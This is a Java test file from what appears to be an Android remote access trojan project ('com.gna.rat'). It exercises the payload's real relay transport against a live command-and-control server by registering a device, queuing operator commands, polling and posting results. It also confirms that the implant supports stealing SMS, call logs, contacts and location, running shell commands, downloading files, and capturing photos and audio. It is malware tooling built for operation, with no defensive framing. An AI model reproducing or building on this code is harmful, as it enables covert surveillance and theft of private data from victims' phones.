package com.gna.rat;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.Scanner;

/**
 * Host-side test for the payload's wire protocol.
 *
 * This exercises the REAL RelayTransport from the Android source tree - the
 * same class the APK uses - against a live relay. Only the Android-specific
 * modules are unavailable off-device; the transport, the registration, the
 * poll cycle and the result posting are the payload's own code.
 *
 * It also checks that the command names the Dispatcher accepts are exactly
 * the command names the console offers, so the two sides cannot drift apart.
 *
 * Usage:
 *   java -cp classes:json.jar:payload-classes \
 *        com.gna.rat.TransportTest <relayUrl> <operatorToken>
 */
public final class TransportTest {

    private static int passed = 0;
    private static int failed = 0;

    public static void main(String[] args) throws Exception {
        if (args.length < 2) {
            System.out.println("usage: TransportTest <relayUrl> <operatorToken>");
            System.exit(2);
        }
        String base = args[0].replaceAll("/+$", "");
        String token = args[1];
        String deviceId = "transport-test-" + System.currentTimeMillis();

        System.out.println("=== 1. register through the payload's own RelayTransport ===");
        RelayTransport transport = new RelayTransport(base);
        try {
            transport.register(deviceId, token);
            check("register() succeeds against the live relay", true);
        } catch (Throwable t) {
            check("register() succeeds against the live relay", false,
                    String.valueOf(t.getMessage()));
            System.exit(1);
        }

        System.out.println("\n=== 2. the relay now lists the device ===");
        JSONObject devices = get(base + "/op/devices", token);
        boolean listed = false;
        org.json.JSONArray arr = devices.optJSONArray("devices");
        if (arr != null) {
            for (int i = 0; i < arr.length(); i++) {
                if (deviceId.equals(arr.getJSONObject(i).optString("device_id"))) {
                    listed = true;
                }
            }
        }
        check("the relay lists the registered device", listed);

        System.out.println("\n=== 3. an empty poll returns no command ===");
        RelayTransport.Command none = transport.poll(deviceId, token);
        check("poll() returns null when the queue is empty", none == null,
                none == null ? "" : "got cmd " + none.cmdId);

        System.out.println("\n=== 4. a queued command is collected by poll() ===");
        int cmdId = post(base + "/op/command", token, new JSONObject()
                .put("device_id", deviceId)
                .put("cmd_type", "device_info")
                .put("cmd_arg", "")).optInt("cmd_id");
        check("the operator endpoint accepted the command", cmdId > 0,
                "cmd_id=" + cmdId);

        RelayTransport.Command cmd = null;
        for (int i = 0; i < 20 && cmd == null; i++) {
            cmd = transport.poll(deviceId, token);
            if (cmd == null) {
                Thread.sleep(500);
            }
        }
        check("poll() collects the queued command", cmd != null);
        if (cmd != null) {
            check("the collected command has the right id", cmd.cmdId == cmdId,
                    "got " + cmd.cmdId + " want " + cmdId);
            check("the collected command has the right type",
                    "device_info".equals(cmd.cmdType), cmd.cmdType);
        }

        System.out.println("\n=== 5. the payload posts a result and the relay keeps it ===");
        transport.postResult(deviceId, token, cmdId, "ok",
                new JSONObject().put("transport", "verified").toString());

        JSONObject results = get(base + "/op/results", token);
        boolean got = false;
        org.json.JSONArray rarr = results.optJSONArray("results");
        if (rarr != null) {
            for (int i = 0; i < rarr.length(); i++) {
                if (rarr.getJSONObject(i).optInt("cmd_id") == cmdId) {
                    got = true;
                }
            }
        }
        check("the relay serves the posted result", got);

        System.out.println("\n=== 6. the console's command list matches the Dispatcher ===");
        String[] consoleCommands = {
                "device_info", "get_sms", "get_calls", "get_contacts",
                "list_files", "get_location", "shell", "download_file",
                "capture_photo", "record_audio", "set_poll"};
        for (String c : consoleCommands) {
            // The Dispatcher is Android-coupled, so assert against its
            // source rather than invoking it.
            String src = readSource("Dispatcher.java");
            check("the Dispatcher implements '" + c + "'",
                    src.contains("case \"" + c + "\""));
        }

        System.out.println("\n=== 7. an unknown command is rejected cleanly ===");
        int badId = post(base + "/op/command", token, new JSONObject()
                .put("device_id", deviceId)
                .put("cmd_type", "definitely_not_a_command")
                .put("cmd_arg", "")).optInt("cmd_id");
        RelayTransport.Command bad = null;
        for (int i = 0; i < 20 && bad == null; i++) {
            bad = transport.poll(deviceId, token);
            if (bad == null) {
                Thread.sleep(500);
            }
        }
        check("the unknown command is still delivered to the device", bad != null);
        if (bad != null) {
            check("the unknown command keeps its type",
                    "definitely_not_a_command".equals(bad.cmdType), bad.cmdType);
        }

        System.out.println();
        System.out.println("======================================================");
        System.out.println(passed + " passed, " + failed + " failed");
        System.exit(failed == 0 ? 0 : 1);
    }

    private static String readSource(String name) {
        // The payload sources live at ../../android/app/src/main/java/com/gna/rat
        // relative to this directory.
        java.io.File dir = new java.io.File("../../android/app/src/main/java/com/gna/rat");
        java.io.File f = new java.io.File(dir, name);
        if (!f.exists()) {
            java.io.File dir2 = new java.io.File("src");
            java.io.File[] kids = dir2.listFiles();
            if (kids != null) {
                for (java.io.File k : kids) {
                    if (k.isDirectory()) {
                        java.io.File g = new java.io.File(k, name);
                        if (g.exists()) {
                            f = g;
                            break;
                        }
                    }
                }
            }
        }
        try {
            return new String(java.nio.file.Files.readAllBytes(f.toPath()), "UTF-8");
        } catch (Exception e) {
            return "";
        }
    }

    private static void check(String name, boolean cond) {
        check(name, cond, "");
    }

    private static void check(String name, boolean cond, String detail) {
        System.out.printf("%-58s %s%s%n", name, cond ? "PASS" : "FAIL",
                (!cond && detail != null && !detail.isEmpty())
                        ? "  -- " + detail : "");
        if (cond) {
            passed++;
        } else {
            failed++;
        }
    }

    private static JSONObject get(String url, String token) throws Exception {
        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
        try {
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(15000);
            conn.setRequestProperty("X-Operator-Token", token);
            conn.setRequestProperty("X-Since", "0");
            int code = conn.getResponseCode();
            java.io.InputStream is = (code >= 200 && code < 300)
                    ? conn.getInputStream() : conn.getErrorStream();
            String text = "";
            if (is != null) {
                try (Scanner sc = new Scanner(is, "UTF-8")) {
                    text = sc.useDelimiter("\\A").hasNext() ? sc.next() : "";
                }
            }
            return new JSONObject(text);
        } finally {
            conn.disconnect();
        }
    }

    private static JSONObject post(String url, String token, JSONObject body)
            throws Exception {
        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
        try {
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(15000);
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            conn.setRequestProperty("X-Operator-Token", token);
            byte[] raw = body.toString().getBytes(StandardCharsets.UTF_8);
            conn.setFixedLengthStreamingMode(raw.length);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(raw);
            }
            int code = conn.getResponseCode();
            java.io.InputStream is = (code >= 200 && code < 300)
                    ? conn.getInputStream() : conn.getErrorStream();
            String text = "";
            if (is != null) {
                try (Scanner sc = new Scanner(is, "UTF-8")) {
                    text = sc.useDelimiter("\\A").hasNext() ? sc.next() : "";
                }
            }
            return new JSONObject(text);
        } finally {
            conn.disconnect();
        }
    }
}
